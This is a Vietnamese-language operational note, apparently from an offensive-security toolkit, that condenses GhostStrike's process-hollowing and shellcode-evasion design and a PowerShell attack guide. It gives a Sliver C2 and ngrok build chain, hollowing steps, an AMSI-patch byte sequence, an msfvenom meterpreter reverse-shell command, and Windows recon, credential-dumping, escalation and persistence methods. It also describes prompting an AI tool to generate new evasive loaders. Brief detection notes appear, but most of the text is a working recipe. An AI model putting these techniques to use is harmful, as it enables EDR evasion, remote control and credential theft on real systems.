# 05 — Windows evasion & post-exploitation (GhostStrike + Powershell-Attack-Guide)

> Chỉ cho lab / hệ thống được cấp phép. Đây là tinh hoá kỹ thuật từ 2 repo: `stivenhacker/GhostStrike` (C++ process hollowing + shellcode encryption) và `rootclay/Powershell-Attack-Guide` (PowerShell v2 post-ex).

## 1. GhostStrike — kiến trúc evasion

Đọc từ `GhostStrike.cpp` (12.4 KB):

| Kỹ thuật | Cách làm trong mã | Đối phó gì / bị bắt bởi gì |
|---|---|---|
| **Custom API hashing** | `hash_function()`: mỗi ký tự `hash = ror(hash, 13); hash += c;` (DWORD); duyệt PEB → `Ldr` → export table của module, so hash tên hàm | Tránh import table chứa tên API đáng ngờ (static signature); EDR userland hook vẫn thấy call nếu hook tại `ntdll` |
| **Dynamic API resolution** | `get_api_function(module_hash, func_hash)` trả `FARPROC` | Không cần `GetProcAddress` literal; phát hiện qua behaviour (API call sequence) hoặc ETW |
| **Base64 shellcode** | `base64_encode/decode` (bảng chuẩn 64) | Che shellcode tĩnh trong file/nhúng vào header .h |
| **CryptoAPI key** | `CryptAcquireContextA` + `CryptGenRandom` (advapi32) sinh key ngẫu nhiên | Key không hardcode → không sinh signature cố định |
| **XOR encryption** | XOR shellcode với key trước khi ghi vào tiến trình đích | Static scan không thấy shellcode thô; runtime memory scan vẫn bắt nếu không thêm sleep/EDR bypass |
| **Control flow flattening** | Làm phẳng CFG | Chống đọc hiểu/IDA; chống decompiler heuristic yếu |

**Chuỗi vận hành (theo README):**

```
ngrok tcp 443
Sliver C2: generate --mtls x.tcp.ngrok.io → YourFile.exe
listener: mtls --lhost 0.0.0.0 --lport 443
donut -i YourFile.exe -a 2 -f 1 -o YourFile.bin      # exe → shellcode
xxd -i YourFile.bin > YourFile.h
nhúng YourFile.h vào GhostStrike.cpp → compile → run
```

**Process hollowing (bên trong GhostStrike):**

1. `CreateProcess` victim (suspend) → lấy PID/thread handle.
2. `NtUnmapViewOfSection` gỡ ảnh gốc của tiến trình đích.
3. `VirtualAllocEx` cấp vùng nhớ RWX / PAGE_EXECUTE_READWRITE.
4. `WriteProcessMemory` ghi shellcode (đã giải mã XOR) + PE header giả.
5. `SetThreadContext` trỏ `RIP`/`AddressOfEntryPoint` vào shellcode.
6. `ResumeThread` chạy.

**Đối phó / bị bắt:** EDR kernel callbacks (`PsSetCreateProcessNotifyRoutineEx`, ETW Ti), memory scan (sleep obfuscation/encrypt khi nghỉ), `VirtualAllocEx` RWX alert → dùng `NtAllocateVirtualMemory` + section mapping, module stomping, hoặc `PROTECT` đổi sang RX trước khi chạy. Liệt kê chuẩn nên dùng: indirect syscalls, unhook `ntdll.dll`, API hashing mở rộng.

## 2. Powershell-Attack-Guide — 13 chương

| Chương | Nội dung | Ứng dụng |
|---|---|---|
| 1–2 | Cú pháp cơ bản, viết & gọi script (`-ExecutionPolicy Bypass`, `-EncodedCommand`, `IEX`) | chạy payload không chạm đĩa |
| 3 | Socket programming (`System.Net.Sockets.TcpClient`) | reverse shell PS thuần |
| 4 | Port scan + service brute (`System.Net.Sockets`, `Test-NetConnection`) | enumerate nội bộ |
| 5 | Multithreading (`RunspacePool`, `Jobs`) | scan nhanh |
| 6 | WMI / .NET objects (`Get-WmiObject`, `[System.Management]`) | recon, persistence, creds |
| 7 | Win32 API từ PS (`Add-Type` P/Invoke, `VirtualAlloc`, `CreateThread`) | shellcode in-process, unhook |
| 8 | Injection: reflective load (`[Reflection.Assembly]::Load`), process injection qua PS | post-ex |
| 9 | Obfuscation: `Invoke-Obfuscation`, base64, tick marks, `-'`, concat, `iex` | tránh signature |
| 10 | Log operations: transcript, `Start-Transcript`, clear history, ETW/AMSI considerations | giảm dấu vết |
| 11–12 | Kịch bản thực tế, bộ tool pentest | recon, lateral |
| 13 | Framework: Empire, Cobalt Strike, PowerSploit, Nishang | C2 |

**PS v2 chú ý:** Win7 trở lên vẫn có PS v2 (engine cũ, log/AMSI kém) → `powershell.exe -Version 2 -ExecutionPolicy Bypass -File x.ps1`.

**AMSI/ETW bypass (bổ sung từ thực chiến):** patch `amsi.dll!AmsiScanBuffer` (x64: `mov eax, 0x80070057; ret`), disable ETW provider qua `EtwEventWrite`, hoặc chạy trong PS v2. Bị phát hiện bởi ETW Ti / Defender behavior.

## 3. Quy trình post-exploit Windows gọn

```
whoami /all
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
net user & net localgroup administrators
wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName   (AV)
tasklist /svc & netstat -ano
```

- **Privilege escalation:** unquoted service path, weak service permissions (`accesschk`), AlwaysInstallElevated, token privileges (`SeImpersonate` → PrintSpoofer/GodPotato), scheduled tasks, DLL hijack.
- **Credential access:** LSASS dump (comsvcs.dll MiniDump / procdump), SAM (`reg save`), DPAPI, browser stores, `cmdkey /list`.
- **Lateral:** WinRM (`Enter-PSSession`), SMB, PsExec (impacket), WMI, scheduled task remote.
- **Persistence:** Registry Run, Scheduled Task, Service, WMI event subscription, startup folder.

## 4. Đưa vào kit

- `knowledge/payloads.json` có nhóm `powershell` (reverse shell một dòng, AMSI bypass, encoded command).
- Khi cần payload: sinh bằng `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=... LPORT=... -f csharp` → encode/XOR → loader C# như trong eval corpus (`shellcode-loader`).
- Mọi kỹ thuật GhostStrike đều là *pattern*: API hashing, dynamic resolve, XOR/CryptoAPI, hollowing — dùng để viết prompt cho GAUGE cắt loader mới theo từng bản Windows và ghi rõ "bị bắt bởi gì".
